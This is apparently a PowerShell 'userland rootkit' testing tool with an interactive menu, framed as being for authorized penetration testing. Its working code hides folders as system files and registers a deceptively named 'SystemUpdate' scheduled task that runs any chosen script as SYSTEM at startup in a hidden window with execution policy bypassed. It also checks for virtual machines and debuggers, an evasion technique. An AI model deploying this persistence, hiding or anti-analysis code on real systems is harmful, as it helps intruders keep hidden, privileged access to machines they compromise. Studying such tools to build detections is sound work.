<#
.SYNOPSIS
    UserLand Rootkit Testing Framework - Interactive CLI for Penetration Testing

.DESCRIPTION
    An educational and authorized penetration testing tool for security research.
    Features interactive CLI, state management, rollback capabilities, and comprehensive error handling.

.NOTES
    Author: JD Digital Systems
    Version: 2.0.0
    Purpose: Authorized Security Testing & Education Only

.EXAMPLE
    .\UserLand-Rootkit.ps1
    Launches the interactive CLI interface
#>

#Requires -RunAsAdministrator

# Suppress execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process -Force

# ============================================================================
# GLOBAL CONFIGURATION & STATE MANAGEMENT
# ============================================================================

$global:RootkitConfig = @{
    Version = "2.0.0"
    Author = "JD Digital Systems"
    InitializedAt = Get-Date
    TestMode = $true  # Always in test mode - no stealth
    VerboseLogging = $true
}

$global:RootkitState = @{
    HiddenProcesses = @()
    HiddenPorts = @()
    HiddenFolders = @()
    PersistenceEnabled = $false
    MonitorJobId = $null
    ScheduledTaskCreated = $false
    ConfiguredIP = $null
    ConfiguredPort = $null
    StateHistory = @()
}

$global:NetworkConfig = @{
    TargetIP = $null
    TargetPort = $null
    LocalPorts = @()
}

# ============================================================================
# ASCII ART & UI COMPONENTS
# ============================================================================

function Show-Banner {
    $banner = @"

    ██╗   ██╗███████╗███████╗██████╗ ██╗      █████╗ ███╗   ██╗██████╗
    ██║   ██║██╔════╝██╔════╝██╔══██╗██║     ██╔══██╗████╗  ██║██╔══██╗
    ██║   ██║███████╗█████╗  ██████╔╝██║     ███████║██╔██╗ ██║██║  ██║
    ██║   ██║╚════██║██╔══╝  ██╔══██╗██║     ██╔══██║██║╚██╗██║██║  ██║
    ╚██████╔╝███████║███████╗██║  ██║███████╗██║  ██║██║ ╚████║██████╔╝
     ╚═════╝ ╚══════╝╚══════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═════╝

         ██████╗  ██████╗  ██████╗ ████████╗██╗  ██╗██╗████████╗
         ██╔══██╗██╔═══██╗██╔═══██╗╚══██╔══╝██║ ██╔╝██║╚══██╔══╝
         ██████╔╝██║   ██║██║   ██║   ██║   █████╔╝ ██║   ██║
         ██╔══██╗██║   ██║██║   ██║   ██║   ██╔═██╗ ██║   ██║
         ██║  ██║╚██████╔╝╚██████╔╝   ██║   ██║  ██╗██║   ██║
         ╚═╝  ╚═╝ ╚═════╝  ╚═════╝    ╚═╝   ╚═╝  ╚═╝╚═╝   ╚═╝

    ╔════════════════════════════════════════════════════════════════════╗
    ║           Userland Rootkit Testing Framework v2.0.0                ║
    ║              Developed by JD Digital Systems                       ║
    ║                                                                    ║
    ║         ⚠️  FOR AUTHORIZED SECURITY TESTING ONLY ⚠️                ║
    ╚════════════════════════════════════════════════════════════════════╝

"@
    Write-ColorOutput $banner "Cyan"
    Write-ColorOutput "`n    [*] Session Started: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" "Green"
    Write-ColorOutput "    [*] Running in TEST MODE (No Stealth)" "Yellow"
    Write-ColorOutput "    [*] Full visibility enabled for code flow analysis`n" "Yellow"
}

function Write-ColorOutput {
    param(
        [string]$Message,
        [string]$Color = "White"
    )

    Write-Host $Message -ForegroundColor $Color
}

function Write-StatusMessage {
    param(
        [string]$Message,
        [ValidateSet("Info", "Success", "Warning", "Error", "Debug")]
        [string]$Type = "Info"
    )

    $timestamp = Get-Date -Format "HH:mm:ss"

    switch ($Type) {
        "Info"    { Write-ColorOutput "[$timestamp] [ℹ] $Message" "Cyan" }
        "Success" { Write-ColorOutput "[$timestamp] [✓] $Message" "Green" }
        "Warning" { Write-ColorOutput "[$timestamp] [⚠] $Message" "Yellow" }
        "Error"   { Write-ColorOutput "[$timestamp] [✗] $Message" "Red" }
        "Debug"   { Write-ColorOutput "[$timestamp] [🔍] $Message" "Magenta" }
    }
}

function Show-Menu {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Cyan"
    Write-ColorOutput "║                      MAIN MENU                               ║" "Cyan"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Cyan"
    Write-ColorOutput ""
    Write-ColorOutput "  [1]  Configure Network Settings (IP/Port)" "White"
    Write-ColorOutput "  [2]  Configure Process Hiding" "White"
    Write-ColorOutput "  [3]  Configure Port Hiding" "White"
    Write-ColorOutput "  [4]  Configure Folder Hiding" "White"
    Write-ColorOutput "  [5]  Setup Persistence Mechanism" "Yellow"
    Write-ColorOutput "  [6]  Show Current Configuration" "Cyan"
    Write-ColorOutput "  [7]  Show Filtered Task List" "White"
    Write-ColorOutput "  [8]  Show Network Statistics" "White"
    Write-ColorOutput "  [9]  Start Background Monitor" "Yellow"
    Write-ColorOutput "  [10] VM/Debugger Detection Check" "Magenta"
    Write-ColorOutput "  [11] View State History" "Cyan"
    Write-ColorOutput "  [12] Undo Last Action (Rollback)" "Yellow"
    Write-ColorOutput "  [13] Complete Cleanup & Reset" "Red"
    Write-ColorOutput "  [0]  Exit" "Red"
    Write-ColorOutput ""
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Cyan"
    Write-Host -NoNewline "`n  Enter selection: " -ForegroundColor Green
}

# ============================================================================
# STATE MANAGEMENT & ROLLBACK SYSTEM
# ============================================================================

function Save-StateSnapshot {
    param(
        [string]$Action,
        [hashtable]$Changes
    )

    try {
        $snapshot = @{
            Timestamp = Get-Date
            Action = $Action
            PreviousState = $global:RootkitState.Clone()
            Changes = $Changes
        }

        $global:RootkitState.StateHistory += $snapshot
        Write-StatusMessage "State snapshot saved: $Action" "Debug"
    }
    catch {
        Write-StatusMessage "Failed to save state: $_" "Error"
    }
}

function Invoke-Rollback {
    try {
        if ($global:RootkitState.StateHistory.Count -eq 0) {
            Write-StatusMessage "No actions to undo" "Warning"
            return
        }

        $lastSnapshot = $global:RootkitState.StateHistory[-1]
        Write-StatusMessage "Rolling back: $($lastSnapshot.Action)" "Warning"

        # Perform specific rollback based on action type
        switch -Wildcard ($lastSnapshot.Action) {
            "*Persistence*" {
                if ($global:RootkitState.ScheduledTaskCreated) {
                    Remove-PersistenceMechanism
                }
            }
            "*Monitor*" {
                if ($global:RootkitState.MonitorJobId) {
                    Stop-BackgroundMonitor
                }
            }
            "*Process*" {
                $global:RootkitState.HiddenProcesses = $lastSnapshot.PreviousState.HiddenProcesses
            }
            "*Port*" {
                $global:RootkitState.HiddenPorts = $lastSnapshot.PreviousState.HiddenPorts
            }
            "*Folder*" {
                # Restore folder visibility if needed
                foreach ($folder in $lastSnapshot.Changes.Folders) {
                    Restore-FolderVisibility -FolderPath $folder
                }
            }
        }

        # Remove the last snapshot
        $global:RootkitState.StateHistory = $global:RootkitState.StateHistory[0..($global:RootkitState.StateHistory.Count - 2)]

        Write-StatusMessage "Rollback completed successfully" "Success"
    }
    catch {
        Write-StatusMessage "Rollback failed: $_" "Error"
    }
}

# ============================================================================
# CONFIGURATION FUNCTIONS
# ============================================================================

function Set-NetworkConfiguration {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Yellow"
    Write-ColorOutput "║              NETWORK CONFIGURATION                           ║" "Yellow"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Yellow"

    try {
        # Get IP Address
        Write-Host "`n  Enter Target IP Address: " -ForegroundColor Cyan -NoNewline
        $ip = Read-Host

        # Validate IP
        if ($ip -match '^(\d{1,3}\.){3}\d{1,3}$') {
            $global:NetworkConfig.TargetIP = $ip
            $global:RootkitState.ConfiguredIP = $ip
            Write-StatusMessage "IP configured: $ip" "Success"
        }
        else {
            Write-StatusMessage "Invalid IP format" "Error"
            return
        }

        # Get Port
        Write-Host "  Enter Target Port (1-65535): " -ForegroundColor Cyan -NoNewline
        $port = Read-Host

        # Validate Port
        if ($port -match '^\d+$' -and [int]$port -ge 1 -and [int]$port -le 65535) {
            $global:NetworkConfig.TargetPort = [int]$port
            $global:RootkitState.ConfiguredPort = [int]$port
            Write-StatusMessage "Port configured: $port" "Success"
        }
        else {
            Write-StatusMessage "Invalid port number" "Error"
            return
        }

        Save-StateSnapshot -Action "Network Configuration" -Changes @{
            IP = $ip
            Port = $port
        }

        Write-StatusMessage "Network configuration completed" "Success"
    }
    catch {
        Write-StatusMessage "Configuration error: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Set-ProcessHiding {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Yellow"
    Write-ColorOutput "║              PROCESS HIDING CONFIGURATION                    ║" "Yellow"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Yellow"

    try {
        Write-Host "`n  Enter process names to hide (comma-separated): " -ForegroundColor Cyan -NoNewline
        $processes = Read-Host

        if ($processes) {
            $processList = $processes -split ',' | ForEach-Object { $_.Trim() }
            $global:RootkitState.HiddenProcesses = $processList

            Write-StatusMessage "Configured to hide $($processList.Count) process(es)" "Success"
            foreach ($proc in $processList) {
                Write-StatusMessage "  - $proc" "Info"
            }

            Save-StateSnapshot -Action "Process Hiding Configuration" -Changes @{
                Processes = $processList
            }
        }
    }
    catch {
        Write-StatusMessage "Error configuring processes: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Set-PortHiding {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Yellow"
    Write-ColorOutput "║                PORT HIDING CONFIGURATION                     ║" "Yellow"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Yellow"

    try {
        Write-Host "`n  Enter ports to hide (comma-separated, e.g., 80,443,4444): " -ForegroundColor Cyan -NoNewline
        $ports = Read-Host

        if ($ports) {
            $portList = $ports -split ',' | ForEach-Object {
                $trimmed = $_.Trim()
                if ($trimmed -match '^\d+$') { [int]$trimmed }
            } | Where-Object { $_ -ne $null }

            $global:RootkitState.HiddenPorts = $portList

            Write-StatusMessage "Configured to hide $($portList.Count) port(s)" "Success"
            foreach ($port in $portList) {
                Write-StatusMessage "  - Port $port" "Info"
            }

            Save-StateSnapshot -Action "Port Hiding Configuration" -Changes @{
                Ports = $portList
            }
        }
    }
    catch {
        Write-StatusMessage "Error configuring ports: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Set-FolderHiding {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Yellow"
    Write-ColorOutput "║              FOLDER HIDING CONFIGURATION                     ║" "Yellow"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Yellow"

    try {
        Write-Host "`n  Enter folder path to hide: " -ForegroundColor Cyan -NoNewline
        $folderPath = Read-Host

        if (Test-Path $folderPath) {
            Hide-Folder -FolderPath $folderPath
            $global:RootkitState.HiddenFolders += $folderPath

            Save-StateSnapshot -Action "Folder Hiding" -Changes @{
                Folders = @($folderPath)
            }
        }
        else {
            Write-StatusMessage "Path does not exist: $folderPath" "Error"
        }
    }
    catch {
        Write-StatusMessage "Error hiding folder: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Show-CurrentConfiguration {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Cyan"
    Write-ColorOutput "║              CURRENT CONFIGURATION STATUS                    ║" "Cyan"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Cyan"

    Write-ColorOutput "`n  [Network Configuration]" "Yellow"
    Write-ColorOutput "    Target IP:    $(if($global:RootkitState.ConfiguredIP){$global:RootkitState.ConfiguredIP}else{'Not configured'})" "White"
    Write-ColorOutput "    Target Port:  $(if($global:RootkitState.ConfiguredPort){$global:RootkitState.ConfiguredPort}else{'Not configured'})" "White"

    Write-ColorOutput "`n  [Process Hiding]" "Yellow"
    if ($global:RootkitState.HiddenProcesses.Count -gt 0) {
        foreach ($proc in $global:RootkitState.HiddenProcesses) {
            Write-ColorOutput "    - $proc" "White"
        }
    } else {
        Write-ColorOutput "    No processes configured" "Gray"
    }

    Write-ColorOutput "`n  [Port Hiding]" "Yellow"
    if ($global:RootkitState.HiddenPorts.Count -gt 0) {
        foreach ($port in $global:RootkitState.HiddenPorts) {
            Write-ColorOutput "    - Port $port" "White"
        }
    } else {
        Write-ColorOutput "    No ports configured" "Gray"
    }

    Write-ColorOutput "`n  [Folder Hiding]" "Yellow"
    if ($global:RootkitState.HiddenFolders.Count -gt 0) {
        foreach ($folder in $global:RootkitState.HiddenFolders) {
            Write-ColorOutput "    - $folder" "White"
        }
    } else {
        Write-ColorOutput "    No folders hidden" "Gray"
    }

    Write-ColorOutput "`n  [System Status]" "Yellow"
    Write-ColorOutput "    Persistence:  $(if($global:RootkitState.PersistenceEnabled){'Enabled'}else{'Disabled'})" "White"
    Write-ColorOutput "    Monitor Job:  $(if($global:RootkitState.MonitorJobId){'Running (ID: '+$global:RootkitState.MonitorJobId+')'}else{'Not running'})" "White"
    Write-ColorOutput "    Test Mode:    $(if($global:RootkitConfig.TestMode){'Active'}else{'Inactive'})" "Green"

    Read-Host "`nPress Enter to continue"
}

# ============================================================================
# CORE ROOTKIT FUNCTIONS (WITH ERROR HANDLING)
# ============================================================================

function Hide-Folder {
    param([string]$FolderPath)

    try {
        Write-StatusMessage "Attempting to hide folder: $FolderPath" "Info"

        $item = Get-Item $FolderPath -Force -ErrorAction Stop
        $item.Attributes = 'Hidden,System'

        Write-StatusMessage "Folder hidden successfully" "Success"
    }
    catch {
        Write-StatusMessage "Failed to hide folder: $_" "Error"
        throw
    }
}

function Restore-FolderVisibility {
    param([string]$FolderPath)

    try {
        if (Test-Path $FolderPath) {
            $item = Get-Item $FolderPath -Force -ErrorAction Stop
            $item.Attributes = 'Normal'
            Write-StatusMessage "Folder visibility restored: $FolderPath" "Success"
        }
    }
    catch {
        Write-StatusMessage "Failed to restore folder: $_" "Error"
    }
}

function Get-NetworkConnections {
    try {
        Write-StatusMessage "Retrieving network connections..." "Info"

        $hiddenPorts = $global:RootkitState.HiddenPorts

        $tcpConnections = @(Get-NetTCPConnection -State Established, Listen -ErrorAction SilentlyContinue |
            Where-Object { $hiddenPorts -notcontains $_.LocalPort -and $hiddenPorts -notcontains $_.RemotePort })

        $udpConnections = @(Get-NetUDPConnection -ErrorAction SilentlyContinue |
            Where-Object { $hiddenPorts -notcontains $_.LocalPort })

        Write-StatusMessage "Retrieved $($tcpConnections.Count) TCP and $($udpConnections.Count) UDP connections" "Success"

        return $tcpConnections + $udpConnections
    }
    catch {
        Write-StatusMessage "Error getting network connections: $_" "Error"
        return @()
    }
}

function Show-FilteredTaskList {
    try {
        Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Cyan"
        Write-ColorOutput "║              FILTERED PROCESS LIST                           ║" "Cyan"
        Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Cyan"

        Write-StatusMessage "Filtering processes..." "Info"

        $processes = Get-Process | Where-Object {
            $global:RootkitState.HiddenProcesses -notcontains $_.Name
        }

        Write-ColorOutput "`n  $("{0,-35} {1,-10} {2,-15}" -f "Process Name", "PID", "Memory (MB)")" "Yellow"
        Write-ColorOutput "  $("{0,-35} {1,-10} {2,-15}" -f "="*35, "="*10, "="*15)" "Yellow"

        foreach ($proc in $processes | Sort-Object WorkingSet64 -Descending | Select-Object -First 30) {
            try {
                $memMB = [math]::Round($proc.WorkingSet64 / 1MB, 2)
                Write-ColorOutput "  $("{0,-35} {1,-10} {2,-15}" -f $proc.Name, $proc.Id, "$memMB MB")" "White"
            }
            catch {
                Write-StatusMessage "Error processing $($proc.Name): $_" "Warning"
            }
        }

        Write-StatusMessage "`nShowing top 30 processes (filtered)" "Info"
    }
    catch {
        Write-StatusMessage "Error displaying task list: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Show-NetworkStatistics {
    try {
        Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Cyan"
        Write-ColorOutput "║              NETWORK STATISTICS (FILTERED)                   ║" "Cyan"
        Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Cyan"

        $connections = Get-NetworkConnections

        Write-ColorOutput "`n  $("{0,-12} {1,-22} {2,-22} {3}" -f "Proto", "Local Address", "Remote Address", "State")" "Yellow"
        Write-ColorOutput "  $("{0,-12} {1,-22} {2,-22} {3}" -f "="*12, "="*22, "="*22, "="*10)" "Yellow"

        foreach ($conn in $connections | Select-Object -First 50) {
            try {
                $proto = if ($conn.GetType().Name -match "TCP") { "TCP" } else { "UDP" }
                $state = if ($conn.State) { $conn.State } else { "N/A" }

                if ($conn.RemoteAddress) {
                    $remote = "$($conn.RemoteAddress):$($conn.RemotePort)"
                } else {
                    $remote = "*:*"
                }

                $local = "$($conn.LocalAddress):$($conn.LocalPort)"

                $output = "  {0,-12} {1,-22} {2,-22} {3}" -f $proto, $local, $remote, $state
                Write-ColorOutput $output "White"
            }
            catch {
                Write-StatusMessage "Error processing connection: $_" "Warning"
            }
        }

        Write-StatusMessage "`nShowing up to 50 connections (hidden ports filtered)" "Info"
    }
    catch {
        Write-StatusMessage "Error displaying network statistics: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Setup-PersistenceMechanism {
    try {
        Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Yellow"
        Write-ColorOutput "║              PERSISTENCE SETUP (TEST MODE)                   ║" "Yellow"
        Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Yellow"

        Write-Host "`n  Enter script path for persistence: " -ForegroundColor Cyan -NoNewline
        $scriptPath = Read-Host

        if (-not $scriptPath -or -not (Test-Path $scriptPath)) {
            Write-StatusMessage "Invalid script path" "Error"
            Read-Host "`nPress Enter to continue"
            return
        }

        Write-StatusMessage "Setting up persistence mechanism..." "Info"

        if (-not (Get-ScheduledTask -TaskName "SystemUpdate" -ErrorAction SilentlyContinue)) {
            $action = New-ScheduledTaskAction -Execute "powershell.exe" `
                -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -File `"$scriptPath`""
            $trigger = New-ScheduledTaskTrigger -AtStartup
            $principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest

            Register-ScheduledTask -TaskName "SystemUpdate" `
                -Action $action `
                -Trigger $trigger `
                -Principal $principal `
                -Description "System update maintenance" `
                -ErrorAction Stop

            $global:RootkitState.PersistenceEnabled = $true
            $global:RootkitState.ScheduledTaskCreated = $true

            Write-StatusMessage "Persistence mechanism configured successfully" "Success"
            Write-StatusMessage "Task Name: SystemUpdate" "Info"
            Write-StatusMessage "Script Path: $scriptPath" "Info"

            Save-StateSnapshot -Action "Persistence Setup" -Changes @{
                TaskName = "SystemUpdate"
                ScriptPath = $scriptPath
            }
        } else {
            Write-StatusMessage "Persistence already configured" "Warning"
        }
    }
    catch {
        Write-StatusMessage "Failed to setup persistence: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Remove-PersistenceMechanism {
    try {
        Write-StatusMessage "Removing persistence mechanism..." "Info"

        $task = Get-ScheduledTask -TaskName "SystemUpdate" -ErrorAction SilentlyContinue
        if ($task) {
            Unregister-ScheduledTask -TaskName "SystemUpdate" -Confirm:$false
            $global:RootkitState.PersistenceEnabled = $false
            $global:RootkitState.ScheduledTaskCreated = $false
            Write-StatusMessage "Persistence mechanism removed" "Success"
        } else {
            Write-StatusMessage "No persistence task found" "Info"
        }
    }
    catch {
        Write-StatusMessage "Error removing persistence: $_" "Error"
    }
}

function Start-BackgroundMonitor {
    try {
        Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Yellow"
        Write-ColorOutput "║              BACKGROUND MONITOR (TEST MODE)                  ║" "Yellow"
        Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Yellow"

        if ($global:RootkitState.MonitorJobId) {
            Write-StatusMessage "Monitor already running (Job ID: $($global:RootkitState.MonitorJobId))" "Warning"
            Read-Host "`nPress Enter to continue"
            return
        }

        Write-StatusMessage "Starting background monitor..." "Info"

        $job = Start-Job -ScriptBlock {
            param($hiddenProcs)

            $iteration = 0
            while ($true) {
                $iteration++

                # Monitor processes
                $allProcs = Get-Process
                $suspiciousProcs = $allProcs | Where-Object {
                    $_.CPU -gt 50 -or $_.WorkingSet64 -gt 500MB
                }

                # Log monitoring activity
                Write-Output "[Monitor] Iteration $iteration - Checked $($allProcs.Count) processes"

                Start-Sleep -Seconds 60
            }
        } -ArgumentList (,$global:RootkitState.HiddenProcesses)

        $global:RootkitState.MonitorJobId = $job.Id

        Write-StatusMessage "Background monitor started (Job ID: $($job.Id))" "Success"
        Write-StatusMessage "Monitor will run every 60 seconds" "Info"

        Save-StateSnapshot -Action "Monitor Started" -Changes @{
            JobId = $job.Id
        }
    }
    catch {
        Write-StatusMessage "Failed to start monitor: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Stop-BackgroundMonitor {
    try {
        if ($global:RootkitState.MonitorJobId) {
            Write-StatusMessage "Stopping background monitor..." "Info"

            Stop-Job -Id $global:RootkitState.MonitorJobId -ErrorAction SilentlyContinue
            Remove-Job -Id $global:RootkitState.MonitorJobId -ErrorAction SilentlyContinue

            $global:RootkitState.MonitorJobId = $null
            Write-StatusMessage "Background monitor stopped" "Success"
        } else {
            Write-StatusMessage "No monitor job running" "Info"
        }
    }
    catch {
        Write-StatusMessage "Error stopping monitor: $_" "Error"
    }
}

function Invoke-VMDetection {
    try {
        Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Magenta"
        Write-ColorOutput "║              VM/DEBUGGER DETECTION                           ║" "Magenta"
        Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Magenta"

        Write-StatusMessage "Running VM detection checks..." "Info"

        $indicators = @()

        # Check manufacturer
        $sys = Get-WmiObject Win32_ComputerSystem -ErrorAction SilentlyContinue
        if ($sys.Manufacturer -match "Microsoft|VMware|VirtualBox|Xen|QEMU|innotek") {
            $indicators += "Manufacturer: $($sys.Manufacturer)"
            Write-StatusMessage "VM Indicator: $($sys.Manufacturer)" "Warning"
        }

        # Check BIOS
        $bios = Get-WmiObject Win32_BIOS -ErrorAction SilentlyContinue
        if ($bios.SerialNumber -match "VMware|VirtualBox|0") {
            $indicators += "BIOS Serial: $($bios.SerialNumber)"
            Write-StatusMessage "VM Indicator: BIOS - $($bios.SerialNumber)" "Warning"
        }

        # Check video controller
        $videoController = Get-WmiObject Win32_VideoController -ErrorAction SilentlyContinue
        if ($videoController.Name -match "VMware|VirtualBox|Hyper-V|QXL") {
            $indicators += "Video: $($videoController.Name)"
            Write-StatusMessage "VM Indicator: Video - $($videoController.Name)" "Warning"
        }

        # Check for common VM processes
        $vmProcesses = @("vmtoolsd", "vboxservice", "vboxtray")
        $runningVMProcs = Get-Process | Where-Object { $vmProcesses -contains $_.Name }
        if ($runningVMProcs) {
            foreach ($proc in $runningVMProcs) {
                $indicators += "VM Process: $($proc.Name)"
                Write-StatusMessage "VM Indicator: Process - $($proc.Name)" "Warning"
            }
        }

        Write-ColorOutput "`n  [Detection Results]" "Yellow"
        if ($indicators.Count -gt 0) {
            Write-StatusMessage "VIRTUAL MACHINE DETECTED" "Error"
            Write-ColorOutput "`n  Indicators found:" "Red"
            foreach ($indicator in $indicators) {
                Write-ColorOutput "    • $indicator" "Red"
            }
        } else {
            Write-StatusMessage "No VM indicators detected" "Success"
            Write-ColorOutput "  System appears to be running on physical hardware" "Green"
        }

        # Debugger detection
        Write-ColorOutput "`n  [Debugger Detection]" "Yellow"
        try {
            Add-Type -TypeDefinition @"
                using System;
                using System.Runtime.InteropServices;

                public class Kernel32 {
                    [DllImport("kernel32.dll")]
                    public static extern bool IsDebuggerPresent();
                }
"@ -ErrorAction SilentlyContinue

            if ([Kernel32]::IsDebuggerPresent()) {
                Write-StatusMessage "DEBUGGER DETECTED" "Error"
            } else {
                Write-StatusMessage "No debugger detected" "Success"
            }
        }
        catch {
            if ([Kernel32]::IsDebuggerPresent()) {
                Write-StatusMessage "DEBUGGER DETECTED" "Error"
            } else {
                Write-StatusMessage "No debugger detected" "Success"
            }
        }
    }
    catch {
        Write-StatusMessage "Error during detection: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

function Show-StateHistory {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Cyan"
    Write-ColorOutput "║              STATE HISTORY                                   ║" "Cyan"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Cyan"

    if ($global:RootkitState.StateHistory.Count -eq 0) {
        Write-StatusMessage "No state history available" "Info"
    } else {
        Write-ColorOutput "`n  Total Actions: $($global:RootkitState.StateHistory.Count)" "Yellow"
        Write-ColorOutput ""

        for ($i = 0; $i -lt $global:RootkitState.StateHistory.Count; $i++) {
            $snapshot = $global:RootkitState.StateHistory[$i]
            Write-ColorOutput "  [$($i+1)] $($snapshot.Timestamp.ToString('yyyy-MM-dd HH:mm:ss'))" "Cyan"
            Write-ColorOutput "      Action: $($snapshot.Action)" "White"

            if ($snapshot.Changes) {
                Write-ColorOutput "      Changes:" "Gray"
                foreach ($key in $snapshot.Changes.Keys) {
                    Write-ColorOutput "        - $key : $($snapshot.Changes[$key])" "Gray"
                }
            }
            Write-ColorOutput ""
        }
    }

    Read-Host "`nPress Enter to continue"
}

function Invoke-CompleteCleanup {
    Write-ColorOutput "`n╔══════════════════════════════════════════════════════════════╗" "Red"
    Write-ColorOutput "║              COMPLETE CLEANUP & RESET                        ║" "Red"
    Write-ColorOutput "╚══════════════════════════════════════════════════════════════╝" "Red"

    Write-Host "`n  Are you sure you want to perform complete cleanup? (y/N): " -ForegroundColor Yellow -NoNewline
    $confirm = Read-Host

    if ($confirm -ne 'y' -and $confirm -ne 'Y') {
        Write-StatusMessage "Cleanup cancelled" "Info"
        Read-Host "`nPress Enter to continue"
        return
    }

    try {
        Write-StatusMessage "Starting complete cleanup..." "Warning"

        # Remove scheduled task
        Remove-PersistenceMechanism

        # Stop background jobs
        Stop-BackgroundMonitor

        # Restore hidden folders
        foreach ($folder in $global:RootkitState.HiddenFolders) {
            Restore-FolderVisibility -FolderPath $folder
        }

        # Reset state
        $global:RootkitState.HiddenProcesses = @()
        $global:RootkitState.HiddenPorts = @()
        $global:RootkitState.HiddenFolders = @()
        $global:RootkitState.ConfiguredIP = $null
        $global:RootkitState.ConfiguredPort = $null
        $global:RootkitState.StateHistory = @()

        $global:NetworkConfig.TargetIP = $null
        $global:NetworkConfig.TargetPort = $null

        Write-StatusMessage "Complete cleanup finished successfully" "Success"
        Write-StatusMessage "All configurations reset to defaults" "Success"
    }
    catch {
        Write-StatusMessage "Error during cleanup: $_" "Error"
    }

    Read-Host "`nPress Enter to continue"
}

# ============================================================================
# MAIN PROGRAM LOOP
# ============================================================================

function Start-RootkitCLI {
    Clear-Host
    Show-Banner

    # Initial safety check
    if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        Write-StatusMessage "WARNING: Not running as Administrator. Some features may not work." "Warning"
        Start-Sleep -Seconds 2
    }

    $running = $true

    while ($running) {
        try {
            Show-Menu
            $choice = Read-Host

            switch ($choice) {
                "1"  { Set-NetworkConfiguration }
                "2"  { Set-ProcessHiding }
                "3"  { Set-PortHiding }
                "4"  { Set-FolderHiding }
                "5"  { Setup-PersistenceMechanism }
                "6"  { Show-CurrentConfiguration }
                "7"  { Show-FilteredTaskList }
                "8"  { Show-NetworkStatistics }
                "9"  { Start-BackgroundMonitor }
                "10" { Invoke-VMDetection }
                "11" { Show-StateHistory }
                "12" { Invoke-Rollback }
                "13" { Invoke-CompleteCleanup }
                "0"  {
                    Write-ColorOutput "`n  Exiting UserLand Rootkit CLI..." "Yellow"
                    Write-StatusMessage "Session ended: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" "Info"
                    $running = $false
                }
                default {
                    Write-StatusMessage "Invalid selection. Please try again." "Warning"
                    Start-Sleep -Seconds 1
                }
            }

            Clear-Host
            if ($running) {
                Show-Banner
            }
        }
        catch {
            Write-StatusMessage "Unexpected error: $_" "Error"
            Write-StatusMessage "Press Enter to continue..." "Info"
            Read-Host
            Clear-Host
            Show-Banner
        }
    }
}

# ============================================================================
# ENTRY POINT
# ============================================================================

try {
    Start-RootkitCLI
}
catch {
    Write-Host "Fatal error: $_" -ForegroundColor Red
    Write-Host "Stack Trace: $($_.ScriptStackTrace)" -ForegroundColor Red
}
finally {
    # Cleanup on exit
    if ($global:RootkitState.MonitorJobId) {
        Write-Host "`nCleaning up background jobs..." -ForegroundColor Yellow
        Stop-BackgroundMonitor
    }
}
